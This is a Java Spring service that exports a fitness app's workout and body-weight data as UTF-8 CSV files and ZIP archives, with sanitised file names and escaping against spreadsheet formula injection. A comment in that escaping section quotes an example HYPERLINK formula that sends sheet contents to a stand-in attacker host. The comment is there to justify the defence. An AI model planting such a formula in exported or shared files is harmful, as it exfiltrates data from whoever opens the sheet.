package com.worktrac.backend.export;

import com.worktrac.backend.bodyweight.BodyWeightDto;
import com.worktrac.backend.bodyweight.BodyWeightService;
import com.worktrac.backend.exercise.ExerciseMuscleResolver;
import com.worktrac.backend.exercise.ExerciseMuscles;
import com.worktrac.backend.exercise.MuscleNames;
import com.worktrac.backend.membership.AccountAccess;
import com.worktrac.backend.person.Person;
import com.worktrac.backend.person.PersonDto;
import com.worktrac.backend.person.PersonService;
import com.worktrac.backend.stats.EpleyCalculator;
import org.springframework.stereotype.Service;
import org.springframework.transaction.annotation.Transactional;

import java.io.ByteArrayOutputStream;
import java.io.IOException;
import java.io.UncheckedIOException;
import java.nio.charset.StandardCharsets;
import java.time.Instant;
import java.time.ZoneOffset;
import java.time.format.DateTimeFormatter;
import java.util.ArrayList;
import java.util.HashSet;
import java.util.List;
import java.util.Locale;
import java.util.Map;
import java.util.Set;
import java.util.stream.Collectors;
import java.util.zip.ZipEntry;
import java.util.zip.ZipOutputStream;

@Service
public class CsvExportService {

    private static final DateTimeFormatter DATE_FMT = DateTimeFormatter.ofPattern("yyyy-MM-dd").withZone(ZoneOffset.UTC);
    // Seconds are part of the contract, not decoration: without them two sets logged in the same
    // minute are indistinguishable on the way back in, so an import cannot tell a genuine second
    // set from a duplicate of the first. See docs/architecture/import-export.md.
    private static final DateTimeFormatter TIME_FMT = DateTimeFormatter.ofPattern("HH:mm:ss").withZone(ZoneOffset.UTC);
    private static final DateTimeFormatter SESSION_START_FMT =
            DateTimeFormatter.ofPattern("yyyy-MM-dd HH:mm:ss").withZone(ZoneOffset.UTC);

    private final PersonService personService;
    private final WorkoutRowProjection workoutRowProjection;
    private final EpleyCalculator epleyCalculator;
    private final ExerciseMuscleResolver exerciseMuscleResolver;
    private final MuscleNames muscleNames;
    private final BodyWeightService bodyWeightService;

    public CsvExportService(PersonService personService, WorkoutRowProjection workoutRowProjection,
                             EpleyCalculator epleyCalculator, ExerciseMuscleResolver exerciseMuscleResolver,
                             MuscleNames muscleNames, BodyWeightService bodyWeightService) {
        this.bodyWeightService = bodyWeightService;
        this.personService = personService;
        this.workoutRowProjection = workoutRowProjection;
        this.epleyCalculator = epleyCalculator;
        this.exerciseMuscleResolver = exerciseMuscleResolver;
        this.muscleNames = muscleNames;
    }

    // UTF-8 with a byte-order mark. A CSV carries no declaration of its own encoding, and Excel
    // (Windows and Mac alike) reads a BOM-less file as the system's legacy code page -- so every
    // non-ASCII character a person typed comes out mangled: a curly apostrophe (UTF-8 E2 80 99)
    // shows as "â€™". The BOM is the only signal Excel honours. Numbers and Sheets accept it, and
    // CsvParser strips it on the way back in, so the import round trip is unaffected.
    //
    // Encoded here, once, for both the single-person download and every entry in the zip, so
    // the two can never disagree about it.
    public record CsvExport(String filename, String content) {
        private static final byte[] UTF8_BOM = {(byte) 0xEF, (byte) 0xBB, (byte) 0xBF};

        public byte[] bytes() {
            byte[] body = content.getBytes(StandardCharsets.UTF_8);
            byte[] withBom = new byte[UTF8_BOM.length + body.length];
            System.arraycopy(UTF8_BOM, 0, withBom, 0, UTF8_BOM.length);
            System.arraycopy(body, 0, withBom, UTF8_BOM.length, body.length);
            return withBom;
        }
    }

    public record ZipExport(String filename, byte[] content) {
    }

    // Columns and ordering match the design prototype's export exactly: one row per
    // set, Set # counted per-exercise-per-session, sessions oldest-first. Date/Time are
    // formatted in UTC (not the viewer's local time) since this is a server-generated
    // file with no per-request timezone signal -- a deliberate, documented divergence
    // from the prototype's client-local-time formatting.
    //
    // Session Start carries the session's own startedAt so a re-import can reconstruct exactly
    // which sets belonged to which workout. Without it an importer has to fall back to "one
    // session per day", which silently merges two workouts done on the same date.
    @Transactional(readOnly = true)
    public CsvExport export(AccountAccess access, Long personId) {
        Person person = personService.requireVisiblePerson(personId, access);

        List<List<String>> rows = new ArrayList<>();
        // Duration (sec) is blank for a strength set and Est. 1RM is blank for a hold -- an empty
        // cell is honest where the column doesn't apply, whereas a 0 reads as a real measurement.
        // Rest (sec) is blank for the same reason whenever it wasn't computed at all (see
        // WorkoutSet.restSeconds): a session's first set of an exercise, or anything logged
        // through the retroactive "past workout" editor.
        //
        // The last four are what a timed routine's review saved beside the measure (V145, V148),
        // appended so every column before them keeps its position. A flag is "Yes" or blank, never
        // "No": blank is what every set that isn't one says, and what a file from before them reads as.
        //
        // Session End is the workout's own end, blank while it is still going. Last for the same
        // reason. Without it an import took the end from the last set's time, which is the time the
        // set was typed in for a past workout and ignores an end someone corrected.
        //
        // Distance and Distance Unit (V178) follow it, at the end for the same reason: blank unless a
        // timed set was logged with one. Warm-up (V195) is "Yes" or blank like the other flags.
        //
        // Time Zone (V205) is last: where the workout was recorded, on every row of it, blank when nobody said.
        // The times beside it stay UTC.
        rows.add(List.of("Date", "Time", "Session Start", "Session Type", "Exercise", "Tags", "Favorite",
                "Custom Fields", "Exercise Note", "Session Note", "Set #", "Weight", "Unit", "Reps",
                "Duration (sec)", "Rest (sec)", "Est. 1RM", "Primary Muscles", "Secondary Muscles",
                "Time Taken (sec)", "Clock Timed", "Weight Not Recorded", "Reps Not Recorded", "Session End",
                "Distance", "Distance Unit", "Warm-up", "Time Zone"));

        // The exercise's muscles, by name, on every row of it -- like Tags. Last, so a spreadsheet
        // someone built against the older columns by position keeps lining up. Every exercise's,
        // library ones included: it describes the file's contents completely, and import writes
        // them only onto an exercise it creates (CsvImportService), so a library row is never
        // touched. One lookup for the account and one for the names, never per row.
        Map<Long, ExerciseMuscles> muscles = exerciseMuscleResolver.forAccount(person.getAccount().getId());
        Map<String, String> muscleNamesByCode = muscleNames.namesByCode();

        for (ExportRow row : workoutRowProjection.project(person)) {
            ExerciseMuscles worked = muscles.getOrDefault(row.exerciseId(), ExerciseMuscles.NONE);
            boolean hold = row.isHold();
            rows.add(List.of(
                    DATE_FMT.format(row.createdAt()),
                    TIME_FMT.format(row.createdAt()),
                    SESSION_START_FMT.format(row.sessionStartedAt()),
                    row.manual() ? "Logged Later" : "Live",
                    row.exerciseName(),
                    formatTags(row),
                    row.favorite() ? "Yes" : "No",
                    formatCustomFields(row),
                    row.exerciseNote() != null ? row.exerciseNote() : "",
                    row.sessionNote() != null ? row.sessionNote() : "",
                    String.valueOf(row.setNumber()),
                    row.weight().toPlainString(),
                    row.unit(),
                    hold ? "" : String.valueOf(row.reps()),
                    hold ? String.valueOf(row.durationSeconds()) : "",
                    row.restSeconds() != null ? String.valueOf(row.restSeconds()) : "",
                    // A missed lift (0 reps) and a warm-up set no record anywhere in the app, so they estimate nothing here.
                    hold || row.reps() == 0 || row.warmup() ? "" : epleyCalculator.estimate1RM(row.weight(), row.reps()).toPlainString(),
                    formatMuscles(worked.primary(), muscleNamesByCode),
                    formatMuscles(worked.secondary(), muscleNamesByCode),
                    row.elapsedSeconds() != null ? String.valueOf(row.elapsedSeconds()) : "",
                    row.clockTimed() ? "Yes" : "",
                    row.weightNotRecorded() ? "Yes" : "",
                    row.repsNotRecorded() ? "Yes" : "",
                    row.sessionEndedAt() != null ? SESSION_START_FMT.format(row.sessionEndedAt()) : "",
                    row.distance() != null ? row.distance().toPlainString() : "",
                    row.distanceUnit() != null ? row.distanceUnit() : "",
                    row.warmup() ? "Yes" : "",
                    row.sessionTimeZone() != null ? row.sessionTimeZone() : ""));
        }

        String csv = join(rows);

        String today = DATE_FMT.format(Instant.now());
        String filename = safeFileName(person.getName()) + "-workout-data-" + today + ".csv";
        return new CsvExport(filename, csv);
    }

    /** Their body weight, a file of its own: the workout file is one an import reads back. */
    @Transactional(readOnly = true)
    public CsvExport exportBodyWeight(AccountAccess access, Long personId) {
        List<BodyWeightDto> entries = bodyWeightService.list(access, personId);
        Person person = personService.requireWritablePerson(personId, access);
        List<List<String>> rows = new ArrayList<>();
        rows.add(List.of("Date", "Weight", "Unit"));
        entries.reversed().forEach(entry ->
                rows.add(List.of(entry.date().toString(), entry.weight().toPlainString(), entry.unit())));
        String today = DATE_FMT.format(Instant.now());
        return new CsvExport(safeFileName(person.getName()) + "-body-weight-" + today + ".csv", join(rows));
    }

    // One CSV per person in the account, zipped together -- lets the "export all data"
    // Settings action download everyone's workout history in one request instead of
    // requiring a separate export per person. Reuses export() per person rather than
    // re-querying, so the two paths can never disagree on formatting.
    @Transactional(readOnly = true)
    public ZipExport exportAll(AccountAccess access) {
        List<PersonDto> people = personService.list(access);

        ByteArrayOutputStream buffer = new ByteArrayOutputStream();
        Set<String> usedEntryNames = new HashSet<>();
        try (ZipOutputStream zip = new ZipOutputStream(buffer)) {
            for (PersonDto person : people) {
                add(zip, export(access, person.id()), person.id(), usedEntryNames);
                if (person.bodyWeightOn()) {
                    add(zip, exportBodyWeight(access, person.id()), person.id(), usedEntryNames);
                }
            }
        } catch (IOException e) {
            throw new UncheckedIOException(e);
        }

        String today = DATE_FMT.format(Instant.now());
        String filename = "workout-data-all-people-" + today + ".zip";
        return new ZipExport(filename, buffer.toByteArray());
    }

    private static void add(ZipOutputStream zip, CsvExport csvExport, Long personId, Set<String> usedEntryNames) throws IOException {
        String entryName = csvExport.filename();
        // Compared ignoring case: Windows and macOS file systems do, so "QA Twin" and
        // "qa twin" unzipped over each other (Duet, Dec 18, F17). Two people whose names
        // differ only by case, or share one, are told apart by id rather than silently
        // overwriting or failing on a duplicate zip entry.
        if (!usedEntryNames.add(entryName.toLowerCase(Locale.ROOT))) {
            entryName = entryName.replace(".csv", "-" + personId + ".csv");
            usedEntryNames.add(entryName.toLowerCase(Locale.ROOT));
        }
        zip.putNextEntry(new ZipEntry(entryName));
        zip.write(csvExport.bytes());
        zip.closeEntry();
    }

    // A person's name as a file name every system can write. A name is free text, so "A/B: Kid?"
    // made a FOLDER inside the zip ("A") holding a name Windows refuses (":" and "?"), and the
    // whole archive failed to unzip there (Duet, Dec 18, F17). Windows' reserved characters, path
    // separators and control characters become "-", as whitespace always did; runs of "-" collapse,
    // and a name that leaves nothing (all symbols) falls back to "person". Leading and trailing dots
    // go too: Windows drops a trailing one, and a leading one hides the file elsewhere.
    static String safeFileName(String name) {
        String cleaned = (name == null ? "" : name)
                .replaceAll("[\\\\/:*?\"<>|\\p{Cntrl}\\s]+", "-")
                .replaceAll("-{2,}", "-")
                .replaceAll("^[-.]+|[-.]+$", "");
        return cleaned.isEmpty() ? "person" : cleaned;
    }

    // A StringBuilder, NOT stream().reduce((a, b) -> a + "\n" + b).
    //
    // That reduce was quadratic: string concatenation copies the whole accumulated result once
    // per row, so a full history cost O(n^2) in bytes moved. At 20,000 sets -- one import file's
    // worth, and a household can hold far more -- producing a ~3 MB file moved tens of gigabytes
    // through memory and pinned a CPU for the duration. Export is deliberately NOT Plus-gated
    // (every household can always take its data out), so this was reachable on Free, and getRaw
    // allows it 60 seconds, so the client waits rather than aborting. Repeated calls were a
    // straightforward way for one account to burn the container's CPU.
    //
    // Output is byte-for-byte identical, which CsvExportControllerTest pins -- the import side
    // matches on exact row identity, so a single separator moving would silently turn a re-import
    // into a pile of duplicates.
    private String join(List<List<String>> rows) {
        StringBuilder csv = new StringBuilder(rows.size() * 96);
        for (int i = 0; i < rows.size(); i++) {
            if (i > 0) {
                csv.append('\n');
            }
            List<String> row = rows.get(i);
            for (int column = 0; column < row.size(); column++) {
                if (column > 0) {
                    csv.append(',');
                }
                csv.append(csvEscape(row.get(column)));
            }
        }
        return csv.toString();
    }

    private String formatTags(ExportRow row) {
        return String.join("; ", row.tags());
    }

    // Display names joined like Tags. A code the names table lacks cannot happen (the foreign key),
    // but would print as the code rather than vanish.
    private static String formatMuscles(List<String> codes, Map<String, String> namesByCode) {
        return codes.stream().map(code -> namesByCode.getOrDefault(code, code)).collect(Collectors.joining("; "));
    }

    // "Name: Value" pairs in the person's own sort order, matching how they appear in the
    // Configure Exercise sheet. A field with no value recorded yet shows just its name.
    private String formatCustomFields(ExportRow row) {
        return row.customFields().stream()
                .map(f -> f.value() != null && !f.value().isBlank()
                        ? f.name() + ": " + f.value()
                        : f.name())
                .collect(Collectors.joining("; "));
    }

    // Spreadsheet formula injection. Exercise names, tags, setup-field names and values, and both
    // kinds of note are all free text a household member typed, and they all land in a file that
    // is opened in Excel, Numbers or Sheets. A value starting = + - @ (or a tab/CR, which some
    // parsers treat the same way) is evaluated as a FORMULA by those applications, so a name like
    //   =HYPERLINK("https://evil.example/?d="&A1,"Click")
    // exfiltrates the sheet to whoever opens it. HYPERLINK and cell-reference tricks do not
    // prompt the way DDE does.
    //
    // The OWASP mitigation is a leading apostrophe, which those applications consume as "treat
    // the rest as text". CsvImportParser.stripFormulaGuard removes it again on the way back in,
    // so the round trip still yields the original string -- without that, exporting and
    // re-importing a name beginning with "-" would produce a DIFFERENT name and duplicate-
    // detection would stop recognising it.
    // THE definition. CsvImportParser reads this same constant rather than keeping its own
    // copy, so the set of characters the exporter guards and the set the importer unguards
    // cannot drift -- the same "one derivation, two consumers" rule the rest of the CSV round
    // trip follows (docs/architecture/import-export.md).
    public static final String FORMULA_TRIGGERS = "=+-@\t\r";

    // Package-private and static so CsvFormulaInjectionTest can assert the escaping directly,
    // with no database and no Spring context.
    static String csvEscape(String value) {
        if (value == null) {
            return "";
        }
        String escaped = value;
        if (!escaped.isEmpty() && FORMULA_TRIGGERS.indexOf(escaped.charAt(0)) >= 0) {
            escaped = "'" + escaped;
        }
        // A bare carriage return breaks row structure just as a newline does, and was missing
        // from this condition.
        if (escaped.contains(",") || escaped.contains("\"") || escaped.contains("\n")
                || escaped.contains("\r") || escaped.startsWith("'")) {
            return "\"" + escaped.replace("\"", "\"\"") + "\"";
        }
        return escaped;
    }
}
